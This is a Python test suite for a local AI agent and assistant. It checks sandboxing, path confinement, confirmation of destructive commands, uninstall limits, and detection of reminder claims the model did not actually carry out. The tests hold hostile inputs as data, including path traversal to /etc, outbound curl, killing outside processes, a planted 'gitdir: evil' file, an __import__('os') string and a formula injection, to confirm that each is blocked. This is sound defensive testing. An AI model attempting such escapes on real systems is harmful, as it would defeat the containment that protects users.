        for cmd in ["python3 -m unittest", "ls -la", "git status", "git diff", "cat a.txt",
                    f"cat {self.root}/a.txt", "echo x > /dev/null", "/usr/bin/env python3 -V"]:
            self.assertIsNone(agent.needs_confirmation(cmd, self.root)[0], cmd)

    def test_paths_stay_inside(self):
        for p in ["../x", "/etc/hosts"]:
            self.assertTrue(self.tools.call("read_file", {"path": p}).startswith("ERROR"), p)
        os.symlink("/etc", self.root / "link")
        self.assertTrue(self.tools.call("read_file", {"path": "link/hosts"}).startswith("ERROR"))
        self.assertIn("DENIED", self.tools.call("run_shell", {"command": "rm a.txt"}))
        self.assertTrue((self.root / "a.txt").exists())

    def test_sandbox(self):
        run = lambda c: agent.run_sandboxed(c, self.root, 20)
        code, out = run("curl -sS -m 5 http://1.1.1.1/")
        self.assertNotEqual(code, 0, out)
        self.assertNotEqual(run("curl -sS -m 5 https://example.com/")[0], 0)
        self.assertEqual(run("echo ok > b.txt && cat b.txt")[1].strip(), "ok")
        outside = Path.home() / ".local-agent-sandbox-test"
        self.assertNotEqual(run(f"touch '{outside}'")[0], 0)
        self.assertFalse(outside.exists())
        victim = subprocess.Popen(["sleep", "30"])
        try:
            self.assertNotEqual(run(f"/bin/kill {victim.pid}")[0], 0)
            self.assertIsNone(victim.poll(), "sandboxed shell must not kill outside processes")
        finally:
            victim.kill()
            victim.wait()
        code, out = run("python3 -c 'import socket;s=socket.create_server((\"127.0.0.1\",0));"
                        "socket.create_connection(s.getsockname(),2);print(\"local ok\")'")
        self.assertIn("local ok", out)

    def test_sandbox_cannot_reach_ui_logs_or_plant_git_config(self):
        import tools, common
        run = lambda c, **kw: agent.run_sandboxed(c, self.root, 20, **kw)
        with socket.create_server(("127.0.0.1", 0)) as ui, mock.patch.dict(tools.CFG, UI_PORT=ui.getsockname()[1]):
            for network in (False, True):
                code, out = run(f"curl -sS -m 3 http://127.0.0.1:{ui.getsockname()[1]}/", network=network)
                self.assertEqual(code, 7, out)  # 7 = could not connect
        self.assertNotEqual(run("echo 'gitdir: evil' > .git")[0], 0)
        self.assertFalse((self.root / ".git").exists())
        log = common.LOGS / "zz-sandbox-test.log"
        log.write_text("private")
        try:
            self.assertNotIn("private", run(f"cat '{log}'", read_home=True)[1])
        finally:
            log.unlink()
        self.assertEqual(common.LOGS.stat().st_mode & 0o077, 0)

    def test_timeout_kills_group_and_output_is_cut(self):
        start = time.monotonic()
        code, _ = agent.run_sandboxed("sleep 30 & echo $! > pid; wait", self.root, 2)
        self.assertIsNone(code)
        self.assertLess(time.monotonic() - start, 10)
        time.sleep(0.5)
        with self.assertRaises(ProcessLookupError):
            os.kill(int((self.root / "pid").read_text()), 0)
        code, out = agent.run_sandboxed("yes x | head -c 100000", self.root, 20)
        self.assertLess(len(out), 8200)

    def test_guards(self):
        t = self.tools
        self.assertIn("read_file", t.call("edit_file", {"path": "a.txt", "old": "two", "new": "2"}))
        t.reset()
        t.call("read_file", {"path": "a.txt"})
        self.assertEqual(t.call("edit_file", {"path": "a.txt", "old": "one", "new": "1"}), "edited a.txt")
        with self.assertRaises(agent.Stop):
            t.call("edit_file", {"path": "a.txt", "old": "one", "new": "1"})
        t.call("run_shell", {"command": "false; echo boom; exit 2"})
        with self.assertRaises(agent.Stop):
            t.call("run_shell", {"command": "false; echo boom; exit 2"})
        t.calls = [(("x", "{}"), "")] * 40
        with self.assertRaises(agent.Stop):
            t.call("list_dir", {})

    def test_parsing(self):
        self.assertIsNone(agent.parse_args_json("read_file", '{"path":"a","start":"3"}')[1])
        for name, raw in [("read_file", "{bad"), ("nope", "{}"), ("read_file", "{}"), ("read_file", '{"path":1}')]:
            self.assertIsNotNone(agent.parse_args_json(name, raw)[1], raw)
        text = '```json\n{"name": "list_dir", "arguments": {"path": "."}}\n```'
        self.assertEqual(agent.calls_in_text(text), [("list_dir", {"path": "."})])
        self.assertEqual(agent.calls_in_text('Done. I added {"name": "list_dir", "arguments": {}}'), [])
        two = 'First:\n```json\n{"name": "list_dir", "arguments": {}}\n```\nthen\n```json\n{"name": "grep", "arguments": {}}\n```'
        self.assertEqual(agent.calls_in_text(two), [("list_dir", {})])

    def test_compaction(self):
        msgs = [{"role": "system", "content": "s"}, {"role": "user", "content": "task"}]
        for i in range(6):
            msgs += [{"role": "assistant", "content": "", "tool_calls": []},
                     {"role": "tool", "tool_call_id": str(i), "content": "x" * agent.CFG["CTX"]}]
        out = agent.compact(msgs, "task", self.tools)
        self.assertLess(agent.tokens(out), agent.CFG["CTX"] * 0.7)
        self.assertEqual([m["role"] for m in out], ["system", "user", "assistant", "tool"])

    def test_checkpoint(self):
        git = lambda *a: subprocess.run(["git", "-C", str(self.root), *a], capture_output=True, text=True, check=True).stdout
        git("init", "-q")
        ref = agent.checkpoint(self.root)
        self.assertEqual(git("show", f"{ref}:a.txt"), "one\ntwo\n")
        self.assertIn("?? a.txt", git("status", "--porcelain"))  # index untouched

    def test_edit_tolerance(self):
        e = agent.apply_edit
        code = "def f():\n    if x:\n        return 1   \n"
        self.assertEqual(e(code, "if x:\n    return 1", "if y:\n    return 2"),
                         "def f():\n    if y:\n        return 2\n")
        self.assertEqual(e("a = \u201chi\u201d\n", 'a = "hi"', "a = 2"), "a = 2\n")
        for bad_old in ("nope", "x"):
            with self.assertRaises(Exception):
                e("x\nx\n", bad_old, "y")

    def test_read_cap_and_syntax_warning(self):
        (self.root / "big.py").write_text("x = 1\n" * 5000)
        out = self.tools.call("read_file", {"path": "big.py"})
        self.assertLess(len(out), tools.READ_LIMIT + 500)
        self.assertIn("start=", out)
        self.assertIn("syntax error", self.tools.call("write_file", {"path": "n.py", "content": "def (:\n"}))
        self.assertIn("edit_file", self.tools.call("write_file", {"path": "big.py", "content": "y"}))

    def test_undo(self):
        git = lambda *a: subprocess.run(["git", "-C", str(self.root), *a], capture_output=True, check=True)
        git("init", "-q")
        ref = agent.checkpoint(self.root)
        (self.root / "a.txt").write_text("changed")
        (self.root / "new.txt").write_text("new")
        agent.undo(self.root, ref)
        self.assertEqual((self.root / "a.txt").read_text(), "one\ntwo\n")
        self.assertFalse((self.root / "new.txt").exists())

    def test_loop_with_fake_model(self):
        def reply(name=None, args="{}", text="", reason="stop"):
            calls = [{"function": {"name": name, "arguments": args}}] if name else []
            return {"message": {"content": text, "tool_calls": calls}, "finish_reason": reason}

        def run(script):
            replies = iter(script)
            with mock.patch.object(agent, "chat", lambda *_a, **_k: next(replies)), \
                    mock.patch.object(agent, "pid_of", lambda *_: 1), mock.patch.object(agent, "RUN", self.root):
                return agent.run_task("t", self.root, lambda *_: False, lambda _s: None)

        ok, msg, n = run([reply("read_file", '{"path":"a.txt"}'), reply("read_file", "{bad"),
                          reply("edit_file", '{"path":"a.txt","old":"two","new":"2"}'), reply(text="done")])
        self.assertEqual((ok, msg, n), (True, "done", 2))
        self.assertEqual((self.root / "a.txt").read_text(), "one\n2\n")
        ok, msg, _ = run([reply("read_file", "{bad")] * 3)  # first try + two retries, then stop
        self.assertFalse(ok)
        self.assertIn("malformed", msg)



class CleanUp(unittest.TestCase):
    def test_list_risk_and_trash(self):
        import clean
        with tempfile.TemporaryDirectory() as d:
            home = Path(d).resolve()
            (home / "Downloads").mkdir(), (home / ".ssh").mkdir(), (home / ".Trash").mkdir()
            moved = []
            (home / "Downloads/x.dmg").write_bytes(b"x" * 5000)
            (home / ".ssh/key").write_bytes(b"k" * 5000)
            (home / "Downloads/small").write_bytes(b"s")
            with mock.patch.object(clean, "HOME", home), mock.patch.object(clean, "BIG", 5000), \
                    mock.patch.object(clean, "move", lambda p: moved.append(p.name)), \
                    mock.patch.object(remind, "DATA", home / "data"):
                items = clean.scan([home])
                self.assertEqual(len(items), 2)
                by_name = {Path(i["path"]).name: k for k, i in items.items()}
                self.assertEqual(clean.run([by_name["x.dmg"]], may_remove=False)[:8], "Removing")
                out = clean.run([by_name["x.dmg"], by_name["key"], "Z"])
            self.assertEqual(moved, ["x.dmg"])  # never the HIGH one
            self.assertIn("kept, HIGH", out)
        self.assertEqual(clean.command("/clean a, c"), ["A", "C"])
        self.assertIsNone(clean.command("clean my room"))


class FalseReminderClaim(unittest.TestCase):
    def test_written_dates(self):
        now = datetime(2026, 12, 10, 11, 0)
        for text, want in (("Friday 08-01-2027 at 12:25", datetime(2027, 1, 8, 12, 25)), ("january 7th 10 AM", datetime(2027, 1, 7, 10, 0)),
                           ("7 Jan 2027 14:25", datetime(2027, 1, 7, 14, 25)), ("on Thu January 7 at 10am", datetime(2027, 1, 7, 10, 0))):
            self.assertEqual(remind.parse_when(text, now), want, text)

    def test_claim_without_a_call_is_retried_then_flagged(self):
        claim = {"message": {"content": "Got it. Set the reminder for January 7th."}}
        call = {"message": {"content": "", "tool_calls": [{"function": {"name": "add_reminder",
                "arguments": '{"text": "appointment", "when": "2027-01-07 10:00"}'}}]}}
        with tempfile.TemporaryDirectory() as d, mock.patch.object(remind, "DATA", Path(d)):
            for replies, kept in ((iter([claim, call, claim]), 1), (iter([claim, claim]), 0)):
                history = []
                (Path(d) / "reminders.json").unlink(missing_ok=True)
                with mock.patch.object(assistant, "chat", lambda *a, **k: next(replies)):
                    out = assistant.turn(history, "remind me", say=lambda s: None)
                self.assertEqual("actually saved" in out, not kept)
                self.assertEqual("appointment" in remind.listing(), bool(kept))
                self.assertNotIn("automatic check", str(history))


class ServerRam(unittest.TestCase):
    @mock.patch.dict(assistant.CFG, {"SERVER_HOST": "192.0.2.1"})
    def test_figures_decide_and_nothing_else_runs(self):
        out = ("exit 0\n total used free shared buff/cache available\nMem: 16000 14800 200 1 1000 900\nSwap: 8000 4000 4000\n\n"
               "some avg10=0.00 avg60=0.00 avg300=12.50 total=1\n\nprocs\n\n941412 warp-svc\n526524 jellyfin\n\n up 3 days\noom=2")
        f = assistant.memory_figures(out)
        self.assertEqual((f["short"], f["oom"], f["stall"]), (True, 2, 12.5))
        self.assertIn("warp-svc 0.9 GB", f["text"])
        self.assertTrue(assistant.about_server_ram("determine if i need a ram upgrade"))
        self.assertFalse(assistant.about_server_ram("does my laptop need more ram"))
        with mock.patch.object(assistant, "server_command", lambda c, *a: "exit 255\nPermission denied"), \
                mock.patch.object(assistant, "chat", side_effect=AssertionError("voted without data")):
            self.assertIn("could not read", assistant.council("ram upgrade for the server?"))


class OldRefusals(unittest.TestCase):
    def test_forgotten_but_the_rest_stays(self):
        history = [{"role": "user", "content": "hi"}, {"role": "assistant", "content": "hello"},
                   {"role": "user", "content": "uninstall it"},
                   {"role": "assistant", "content": "I cannot directly execute commands on your MacBook."},
                   {"role": "user", "content": "bye"}, {"role": "assistant", "content": "bye"}]
        assistant.drop_refusals(history)
        self.assertEqual([m["content"] for m in history], ["hi", "hello", "bye", "bye"])
        self.assertTrue(any(re.search(p, "hermes uninstall") for p, _ in assistant.DESTRUCTIVE))


class Uninstall(unittest.TestCase):
    def test_exact_parts_only_after_allow(self):
        import clean
        with tempfile.TemporaryDirectory() as d:
            home = Path(d).resolve()
            for p in (".toolx", ".local/bin", "Library/Caches/toolx", "Library/Caches/toolxtra", "Library/LaunchAgents"):
                (home / p).mkdir(parents=True)
            (home / ".local/bin/toolx").write_text("#!")
            (home / "Library/LaunchAgents/ai.toolx.gateway.plist").write_text("x")
            moved, cards = [], []
            with mock.patch.object(clean, "HOME", home), mock.patch.object(clean, "BREW", home / "none"), \
                    mock.patch.object(clean, "move", lambda p: moved.append(p.name)), \
                    mock.patch.object(clean.subprocess, "run"):
                self.assertIn("did not approve", clean.uninstall("toolx", lambda c, w: cards.append(c)))
                self.assertEqual(moved, [])
                self.assertIn("4 of 4", clean.uninstall("ToolX", lambda c, w: True))
                for bad in ("firefox", "ssh", "../etc", ".zshrc", "a"):
                    self.assertRaises(ValueError, clean.uninstall, bad, lambda c, w: True)
            self.assertEqual(sorted(moved), [".toolx", "ai.toolx.gateway.plist", "toolx", "toolx"])
            self.assertNotIn("toolxtra", cards[0])


class CoworkAndChats(unittest.TestCase):
    def test_folders_backup_chats_and_sums(self):
        import chats, cowork
        with tempfile.TemporaryDirectory() as d:
            home = Path(d).resolve()
            for p in ("Downloads/job", "Library/x", ".ssh", "agent/local-agent"):
                (home / p).mkdir(parents=True)
            (home / "Downloads/job/a.txt").write_text("keep me")
            with mock.patch.object(cowork, "HOME", home), mock.patch.object(cowork, "ROOT", home / "agent/local-agent"), \
                    mock.patch.object(remind, "DATA", home / "data"):
                self.assertEqual(cowork.folder("Downloads/job"), home / "Downloads/job")
                for bad in (".", "Library/x", ".ssh", "agent", "/etc", "nope"):
                    self.assertRaises(ValueError, cowork.folder, bad)
                self.assertEqual((cowork.backup(home / "Downloads/job") / "a.txt").read_text(), "keep me")
                ident = chats.new_id()
                chats.save(ident, [{"role": "user", "content": "hello  there"}])
                self.assertEqual(chats.listing(), [{"id": ident, "title": "hello there"}])
                self.assertRaises(ValueError, chats.load, "../ui-key")
        self.assertEqual(assistant.calculate("1,200 * 21%100").split(" (final")[0], "1,200 * 21%100 = 0")
        self.assertEqual(assistant.calculate("2^10 + 6/4").split(" (final")[0], "2^10 + 6/4 = 1025.5")
        for bad in ("__import__('os')", "9**9**9", "1/0"):
            self.assertRaises(ValueError, assistant.calculate, bad)


class OfficeSuite(unittest.TestCase):
    def test_sheets_decks_and_import(self):
        import docs, office
        with tempfile.TemporaryDirectory() as d, mock.patch.object(docs, "DOCS", Path(d)):
            office.write_sheet("Budget", [["Item", "Cost"], ["Rent", "900"], ["Food", "250.5"], ["Total", "=SUM(B2:B3)"]])
            self.assertEqual(office.set_cells("budget", "B3=300; C1=Note; C2==HYPERLINK(1)"), 3)
            import openpyxl
            sheet = openpyxl.load_workbook(Path(d) / "budget.xlsx").active
            self.assertEqual((sheet["B3"].value, sheet["B4"].value), (300, "=SUM(B2:B3)"))
            self.assertEqual(sheet["C2"].data_type, "s")  # not a live formula
            text = ("# Water\n\nBy me\n\n## Facts\n- one\n  - two\nNotes: slow down\n\n## Numbers\nChart: A=1, B=2\n\n"
                    "## Table\n| a | b |\n|---|---|\n| 1 | 2 |\n\n## Long\n" + "- x\n" * 11)
            self.assertEqual([s["title"] for s in office.parse_deck(text)][-2:], ["Long", "Long (cont.)"])
            made = office.write_deck("Water", text, "nerv")
            back = office.pptx_markdown(made)
            for wanted in ("# Water", "## Facts", "  - two", "| 1 | 2 |"):
                self.assertIn(wanted, back)
            self.assertEqual(office.import_file(made), {"kind": "deck", "name": "water-2"})
            self.assertRaises(ValueError, office.write_deck, "Water", text, "pink")

if __name__ == "__main__":
    unittest.main()
